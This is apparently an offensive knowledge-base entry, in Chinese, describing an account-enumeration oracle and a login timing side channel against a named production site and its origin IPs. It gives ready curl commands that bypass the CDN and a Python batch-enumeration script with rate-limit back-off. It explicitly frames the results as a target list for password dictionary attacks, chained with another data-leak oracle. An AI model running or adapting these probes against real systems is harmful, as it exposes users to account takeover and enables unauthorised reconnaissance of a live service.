# HCAI / Sub2API `POST /api/v1/auth/send-verify-code` 零凭据账号存在性 oracle（单发确定性）

> 目标产品：HCAI / Sub2API 系（Go + Gin，本例 `0.2.20-hcai`）。
> 指纹：`GET /api/v1/settings/public` → 200，正文含 `version` / `registration_enabled` / `email_verify_enabled`。
> 本条目覆盖两个实例的实测回执，脚本与判据通用。

## 0. 判据速查（单发即定，不需要采样统计）

零凭据发一个 JSON，四种回执：

| 回执 | 含义 |
|---|---|
| `409 / 69B` `{"code":409,"message":"email already exists","reason":"EMAIL_EXISTS"}` | **该邮箱已是本实例注册用户** |
| `200 / 102B` `{"code":0,"message":"success","data":{"message":"Verification code sent successfully","countdown":60}}` | 该邮箱未注册（验证码已发出） |
| `400 / 672B` `{"reason":"EMAIL_SUFFIX_NOT_ALLOWED","metadata":{"allowed_suffix_count":"22",...}}` | 邮箱后缀不在白名单 → **换后缀重试，不是结论** |
| `429 / 85B` `{"error":"rate limit exceeded",...}` | 限速 → **不是结论**，退避后重测 |

status（409 vs 200）、bytes（69 vs 102）、正文 reason 三面全可分 ⇒ 单发即可判定任意邮箱是否为本实例注册用户。

## 1. 实例矩阵（复用时先对档）

| 实例 | 源站 | 409 分支 | 限速口径 |
|---|---|---|---|
| 生产 `mail.hctopup.com`（`0.2.20-hcai`） | `173.208.167.121:443` | **有**：409/69B（2026-11-11 实测） | ≥5s/发（按真实出口 IP） |
| `ai-dev.hctopup.com` | `103.159.89.6:443` | 有：409/69B | 同出口约 6 发即 429/85B，退避 30–60s |

> **修正旧情报**：本条目上一版写「生产 mail 实例无 409 分支」，该结论已被 2026-11-11 实测推翻
> —— 生产 mail 对 `support@hctopup.com` 稳定回 409/69B `EMAIL_EXISTS`。
> 后续复用时以本矩阵为准，不要沿用「生产无 409」的假设；但也别假设所有实例都有，先跑正负对照再下结论。

## 2. 前置条件

- **零凭据**：无 Cookie、无 Authorization、无需注册任何账号。
- **能直连源站**：`curl -sk -4 --noproxy '*' --resolve <host>:443:<源站IP>`。
  域名常被 CDN 前置，解析到 CDN 会导致看到的是 CDN 的响应而不是应用回执；
  走系统/平台代理也常被改写或拦 —— 这是本类接口最常见的假阴性来源。
- **浏览器 UA**（Chrome/131 级别）。默认 UA / 空 UA 可能被边缘拦。
- `Content-Type: application/json`；带 `Origin` / `Referer: https://<host>` 更稳。
- 目标邮箱必须落在站点**邮箱后缀白名单**内（本例 22 个域：`qq.com` / `gmail.com` / `aol.com` 等）。
  先拿一个域外地址打一发，若回 `400 EMAIL_SUFFIX_NOT_ALLOWED`，从 `metadata` 里把白名单读出来再继续。

## 3. 三发定性（正控 → 负控 → 边界对照，顺序不能省）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
H=mail.hctopup.com
IP=173.208.167.121            # 换成实测源站 IP；不确定就先去掉 --resolve 试域名
CURL="curl -sk -4 --noproxy '*' --resolve $H:443:$IP"
J='Content-Type: application/json'

# ① 正控：站点上已知存在的邮箱 → 期望 409 / 69B / EMAIL_EXISTS
$CURL -A "$UA" -X POST "https://$H/api/v1/auth/send-verify-code" \
  -H "$J" -H "Origin: https://$H" -H "Referer: https://$H/register" \
  --data '{"email":"support@hctopup.com"}' -w '\n%{http_code} %{size_download} %{time_total}\n'
#   → HTTP 409 / 69B
#     {"code":409,"message":"email already exists","reason":"EMAIL_EXISTS"}

# ② 负控：随机不存在邮箱 → 期望 200 / 102B / code:0
$CURL -A "$UA" -X POST "https://$H/api/v1/auth/send-verify-code" \
  -H "$J" --data "{\"email\":\"zz-noexist-$(date +%s)@qq.com\"}" \
  -w '\n%{http_code} %{size_download} %{time_total}\n'
#   → HTTP 200 / 102B
#     {"code":0,"message":"success","data":{"message":"Verification code sent successfully","countdown":60}}

# ③ 边界对照：证明请求真进应用层、差异来自业务分支而非网关
$CURL -A "$UA" -X POST "https://$H/api/v1/auth/send-verify-code" \
  -H "$J" --data '{"email":"probe@not-in-whitelist.example"}' \
  -w '\n%{http_code} %{size_download}\n'
#   → 400 / 672B {"reason":"EMAIL_SUFFIX_NOT_ALLOWED","metadata":{"allowed_suffix_count":"22",...}}

$CURL -A "$UA" "https://$H/api/v1/admin/users?page=1" -w '\n%{http_code} %{size_download}\n'
#   → 401 / 58B {"code":"UNAUTHORIZED","message":"Authorization required"}
```

第 ③ 步很关键：后缀白名单与 admin 鉴权都真实生效，说明 ①/② 的 409/200 差异来自
「账号是否已注册」这一业务分支，而不是边缘/CDN 的差别对待。

## 4. 第二信道：`POST /api/v1/auth/login` 时延侧信道（交叉印证）

同一实例的登录接口对两档账号返回**逐字节同形**的 401/81B：

```json
{"code":401,"message":"invalid email or password","reason":"INVALID_CREDENTIALS"}
```

但已注册邮箱会走完 bcrypt 比对慢路径，不存在邮箱在用户查询阶段提前返回。复现（各 4 发，间隔 5s，单出口）：

```bash
for i in 1 2 3 4; do
  $CURL -A "$UA" -X POST "https://$H/api/v1/auth/login" -H "$J" \
    -H "Origin: https://$H" \
    --data '{"email":"support@hctopup.com","password":"WrongPass!x1"}' \
    -o /dev/null -w "POS %{http_code} %{size_download} %{time_total}\n"; sleep 5
done
for i in 1 2 3 4; do
  $CURL -A "$UA" -X POST "https://$H/api/v1/auth/login" -H "$J" \
    --data "{\"email\":\"zz-nx-$RANDOM@qq.com\",\"password\":\"WrongPass!x1\"}" \
    -o /dev/null -w "NEG %{http_code} %{size_download} %{time_total}\n"; sleep 5
done
```

实测（生产 mail 实例）：

| 分组 | 响应 | 耗时（4 发） |
|---|---|---|
| POS `support@hctopup.com` | 401 / 81B `INVALID_CREDENTIALS` | 1.3277 / 1.3143 / 1.6635 / 1.3132 s |
| NEG 随机 `@qq.com` | 401 / 81B（逐字节同上） | 0.9314 / 0.9359 / 0.9593 / 0.9429 s |

`min(POS)=1.3132s > max(NEG)=0.9593s`，4v4 零重叠、方向全一致 ⇒ 判据成立。
差分来自 bcrypt 慢路径，量级约 0.38s，远大于网络抖动，但**必须单出口、串行、间隔 ≥5s**，
否则并行请求/换出口会把时序抹平。判读建议取多次采样的 min/max 区间是否重叠，而不是单发。

细节与失败排查另见 kb#27345（同一实例的登录时延侧信道专项条目）。

## 5. 批量枚举脚本（curl 子进程版，自带 --resolve / 429 退避 / 限速）

```python
#!/usr/bin/env python3
# 用法: python hcai_enum.py emails.txt [--host mail.hctopup.com] [--ip 173.208.167.121] [--rate 5]
import sys, time, json, subprocess

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

def probe(email, host, ip, timeout=30):
    url = f"https://{host}/api/v1/auth/send-verify-code"
    cmd = ["curl", "-sk", "-4", "--noproxy", "*"]
    if ip:
        cmd += ["--resolve", f"{host}:443:{ip}"]
    cmd += ["-m", str(timeout), "-A", UA,
            "-H", "Content-Type: application/json",
            "-H", f"Origin: https://{host}",
            "-H", f"Referer: https://{host}/register",
            "-X", "POST", "-d", json.dumps({"email": email}),
            "-w", "\n%{http_code} %{size_download}", url]
    out = subprocess.run(cmd, capture_output=True, text=True).stdout
    body, _, meta = out.rpartition("\n")
    parts = meta.split()
    if len(parts) < 2:
        return ("NO_RESP", "000", "0", body[:80])
    code, size = parts[0], parts[1]
    if code == "409" and "EMAIL_EXISTS" in body:
        return ("EXISTS", code, size, "")
    if code == "200":
        return ("FREE", code, size, "")
    if code == "429":
        return ("RATELIMIT", code, size, "")
    return ("OTHER", code, size, body[:120].replace("\n", " "))

def main():
    args = sys.argv[1:]
    if not args:
        print(__doc__ or "usage: hcai_enum.py emails.txt [--host H] [--ip IP] [--rate S]"); return
    lst = args[0]
    host = args[args.index("--host") + 1] if "--host" in args else "mail.hctopup.com"
    ip = args[args.index("--ip") + 1] if "--ip" in args else ""
    rate = float(args[args.index("--rate") + 1]) if "--rate" in args else 5.0

    for line in open(lst, encoding="utf-8"):
        e = line.strip()
        if not e or e.startswith("#"):
            continue
        verdict, code, size, extra = probe(e, host, ip)
        tries = 0
        while verdict == "RATELIMIT" and tries < 3:      # 429 不是结论
            time.sleep(rate * 6); tries += 1
            verdict, code, size, extra = probe(e, host, ip)
        print(f"{verdict}\t{e}\t{code}/{size}B\t{extra}", flush=True)
        time.sleep(rate)

if __name__ == "__main__":
    main()
```

判读只认三元组 `(status, bytes, reason)`：
`409/69B/EMAIL_EXISTS` = 已注册；`200/102B/code:0` = 未注册；
`429` = 限速（退避重测）；`400/672B/EMAIL_SUFFIX_NOT_ALLOWED` = 换后缀；
其它状态码先停下来核对实例，不要当结论。

## 6. 同实例的旁路排查（哪些信道**不能**用）

- `POST /api/v1/auth/forgot-password` → **中性**：存在与不存在邮箱恒返回
  `200 / 128B`「If your email is registered, you will receive a password reset link shortly.」
  同一文案，不能复用为第二个 oracle。
- `POST /api/v1/auth/reset-password` 的 token 是 64hex 一次性、限时，不可穷举（参见 kb#492）。
- `POST /api/v1/auth/register` 需要 `verify_code`（缺码 → `400 / 88B {"reason":"EMAIL_VERIFY_REQUIRED"}`），
  且口令有最小长度校验 → 无法绕过发码直接自助注册。
- `GET /api/v1/setup/status|install` → `404 / 18B "404 page not found"`，无安装面。
- `GET /api/v1/admin/*`（users / redeem-codes / redeem-codes/stats 等）→ 全部 `401 / 58B UNAUTHORIZED`。

## 7. 影响边界（如实定级）

- 只泄露「该邮箱是否为本实例注册用户」这一布尔值；**不返回**口令、余额、角色、订单、兑换码。
- 未取得任何会话 / JWT / 订单 / 兑换码。
- 增益在于**口令轴前置筛选**：先按存在性筛出真账号，再只对真账号跑字典，
  可把无效请求与风控噪声砍到最低。
- 与同主体已确认的明文账务 oracle（`GET /api/user-report?email=`，见 kb#27284）串联时，
  可先把排行榜里的掩码邮箱还原为明文，再零成本确认其是否为主站账号，形成准确的目标清单。
  注意：这条串联只到「确认存在」，仍不构成接管。

## 8. 证伪条件（任一成立即判据失效，停手）

1. 已知存在的邮箱在 `send-verify-code` 上返回 `200` 而非 `409`；
2. 随机不存在的邮箱出现 `409`；
3. 409 只在 429 之后出现（那是限速残留而非业务分支）；
4. POS / NEG 登录时延分布明显重叠。

生产 mail 实例实测：(1) 1/1 命中 409；(2) 0/1 命中；(3) 未触发；(4) 4v4 零重叠。

## 9. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| 全 403 / Cloudflare 质询页 | 走了代理或未带浏览器 UA → `--noproxy '*'` 直连 + 补 Chrome UA |
| 全部 404 / 18B | 端点路径不对（版本/部署差异）或打到了 CDN 边缘 → 回前端 bundle 核对路径，或 `--resolve` 钉源站 |
| 全 400 `EMAIL_SUFFIX_NOT_ALLOWED` | 邮箱后缀不在白名单 → 从 `metadata` 读 22 域白名单后换地址 |
| 全 429 | 单出口配额耗尽 → 退避 60s+ 或换出口；**不要把 429 当阴性** |
| 正控拿不到 409 | 该实例可能确实没有存在性分支 → 用登录时延信道（第 4 节）兜底，再决定是否放弃 |
| 时延测不出差异 | 并行发了 / 换了出口 / 走了代理 / 间隔太短 → 单出口 + 串行 + 间隔 ≥5s + 4 发以上 |

## 10. 关联条目

- **kb#484**：Sub2API 通用邮箱枚举脚本（`409/69B` vs `200/102B` 判定表、批量脚本、CDN `_guard` 注意事项）。
- **kb#27345**：同一 mail.hctopup.com 的 `/api/v1/auth/login` 时延侧信道专项（401/81B 同形，1.336s vs 0.949s）。
- **kb#27284**：`GET /api/user-report?email=` 零鉴权明文账务 oracle（可把掩码邮箱还原为明文，再喂本条做存在性确认）。
- **kb#492**：Sub2API 密码重置链审查（`forgot-password` 中性、reset token 64hex 不可穷举的依据）。